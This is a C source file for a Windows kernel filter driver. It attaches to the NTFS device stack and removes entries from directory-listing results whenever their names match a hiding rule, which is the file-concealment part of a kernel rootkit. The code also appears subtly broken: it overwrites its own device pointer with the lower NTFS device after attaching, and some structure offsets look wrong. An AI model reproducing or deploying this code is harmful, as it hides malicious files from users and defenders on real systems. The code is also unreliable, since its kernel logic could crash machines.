#include "RhMon.h" /* brings in ntifs.h; including it again after ntddk.h conflicts */

/* Fixes vs. the original sketch: the filter device is actually attached to
   the NTFS stack (IoAttachDeviceToDeviceStack) — the sketch created it but
   never attached it, so no IRP would ever arrive. Dispatch forwards to the
   lower device object, not to the NTFS device directly. Teardown detaches
   before deleting. */

PDEVICE_OBJECT g_FsFilter = NULL;
static PDEVICE_OBJECT g_Ntfs = NULL;
static BOOLEAN g_Attached = FALSE;

typedef struct { ULONG Class, NameOff, NameLenOff, Hdr; } DIR_LAYOUT;
static const DIR_LAYOUT g_Layouts[] = {
    { FileDirectoryInformation,       0x38, 0x3C, 0x40 },
    { FileFullDirectoryInformation,   0x44, 0x48, 0x4C },
    { FileBothDirectoryInformation,   0x5E, 0x62, 0x66 },
    { FileNamesInformation,           0x0C, 0x08, 0x10 },
    { FileIdBothDirectoryInformation, 0x68, 0x6C, 0x70 },
    { FileIdFullDirectoryInformation, 0x50, 0x54, 0x58 },
    { FileIdExtdDirectoryInformation, 0x48, 0x4C, 0x50 },
};

static const DIR_LAYOUT *RhmonLayout(ULONG c)
{
    for (ULONG i = 0; i < ARRAYSIZE(g_Layouts); i++) if (g_Layouts[i].Class == c) return &g_Layouts[i];
    return NULL;
}

static NTSTATUS RhmonDirCompletion(PDEVICE_OBJECT dev, PIRP irp, PVOID ctx)
{
    PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(irp);
    const DIR_LAYOUT *l;
    PUCHAR buf;
    ULONG len, off = 0, removed = 0, any = 0;
    UNREFERENCED_PARAMETER(dev); UNREFERENCED_PARAMETER(ctx);

    if (!NT_SUCCESS(irp->IoStatus.Status) && irp->IoStatus.Status != STATUS_BUFFER_OVERFLOW)
        return STATUS_SUCCESS;
    if (!irp->IoStatus.Information) return STATUS_SUCCESS;
    l = RhmonLayout(sp->Parameters.QueryDirectory.FileInformationClass);
    if (!l) return STATUS_SUCCESS;

    /* Buffered IRPs carry the buffer in SystemBuffer; direct IRPs carry an
       MDL. DO_DIRECT_IO on our device (set below) makes NTFS attach an MDL
       for query-directory. UserBuffer probing is refused: at IRQL up to
       APC_LEVEL a crossed-page write would fault into the wrong process. */
    buf = (PUCHAR)irp->AssociatedIrp.SystemBuffer;
    if (!buf && irp->MdlAddress)
        buf = (PUCHAR)MmGetSystemAddressForMdlSafe(irp->MdlAddress, NormalPagePriority);
    if (!buf) return STATUS_SUCCESS;
    len = (ULONG)irp->IoStatus.Information;

    while (off + l->Hdr <= len) {
        PUCHAR rec = buf + off;
        ULONG next = *(ULONG *)rec;
        ULONG rl = next ? next : (len - off);
        UNICODE_STRING u;
        if (rl < l->Hdr || off + rl > len) break;
        u.Length = u.MaximumLength = (USHORT)min(*(ULONG *)(rec + l->NameLenOff), 0xFFFE);
        u.Buffer = (PWCHAR)(rec + l->NameOff);
        if (RhmonNameHidden(&u)) {
            RtlMoveMemory(rec, rec + rl, len - off - rl);
            len -= rl;
            removed++;
            continue;
        }
        any = 1;
        if (!next) break;
        off += rl;
    }
    if (removed) {
        RhmonBumpDir();
        irp->IoStatus.Information = len;
        sp->Parameters.QueryDirectory.Length = len;
        if (!any) irp->IoStatus.Status = STATUS_BUFFER_OVERFLOW;
    }
    return STATUS_SUCCESS;
}

NTSTATUS RhmonFsDispatch(PDEVICE_OBJECT dev, PIRP irp)
{
    PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(irp);
    PDEVICE_OBJECT lower = IoGetLowerDeviceObject(dev);
    UNREFERENCED_PARAMETER(dev);
    if (!lower) lower = g_Ntfs;
    if (sp->MajorFunction == IRP_MJ_DIRECTORY_CONTROL && sp->MinorFunction == IRP_MN_QUERY_DIRECTORY) {
        IoCopyCurrentIrpStackLocationToNext(irp);
        IoSetCompletionRoutine(irp, RhmonDirCompletion, NULL, TRUE, TRUE, TRUE);
        return IoCallDriver(lower, irp);
    }
    IoSkipCurrentIrpStackLocation(irp);
    return IoCallDriver(lower, irp);
}

NTSTATUS RhmonInitFs(VOID)
{
    UNICODE_STRING ntfs = RTL_CONSTANT_STRING(L"\\FileSystem\\Ntfs");
    NTSTATUS st = IoGetDeviceObjectPointer(&ntfs, FILE_ALL_ACCESS, NULL, &g_Ntfs);
    if (!NT_SUCCESS(st)) return st;
    st = IoCreateDevice(g_DriverObj, 0, NULL, FILE_DEVICE_DISK_FILE_SYSTEM, 0, FALSE, &g_FsFilter);
    if (!NT_SUCCESS(st)) { ObDereferenceObject(g_Ntfs); g_Ntfs = NULL; return st; }
    /* Direct IO so completion receives an MDL instead of a raw UserBuffer
       (filtered query-directory IRPs may arrive with MdlAddress == NULL). */
    g_FsFilter->Flags |= DO_DIRECT_IO;
    g_FsFilter->StackSize = g_Ntfs->StackSize + 1;
    g_FsFilter->AlignmentRequirement = g_Ntfs->AlignmentRequirement;
    {
        PDEVICE_OBJECT top = IoAttachDeviceToDeviceStack(g_FsFilter, g_Ntfs);
        if (!top) {
            IoDeleteDevice(g_FsFilter); g_FsFilter = NULL;
            ObDereferenceObject(g_Ntfs); g_Ntfs = NULL;
            return STATUS_UNSUCCESSFUL;
        }
        g_FsFilter = top;
    }
    g_Attached = TRUE;
    ClearFlag(g_FsFilter->Flags, DO_DEVICE_INITIALIZING);
    return STATUS_SUCCESS;
}

VOID RhmonTeardownFs(VOID)
{
    if (g_FsFilter && g_Attached) { IoDetachDevice(g_FsFilter); g_Attached = FALSE; }
    if (g_FsFilter) { IoDeleteDevice(g_FsFilter); g_FsFilter = NULL; }
    if (g_Ntfs) { ObDereferenceObject(g_Ntfs); g_Ntfs = NULL; }
}
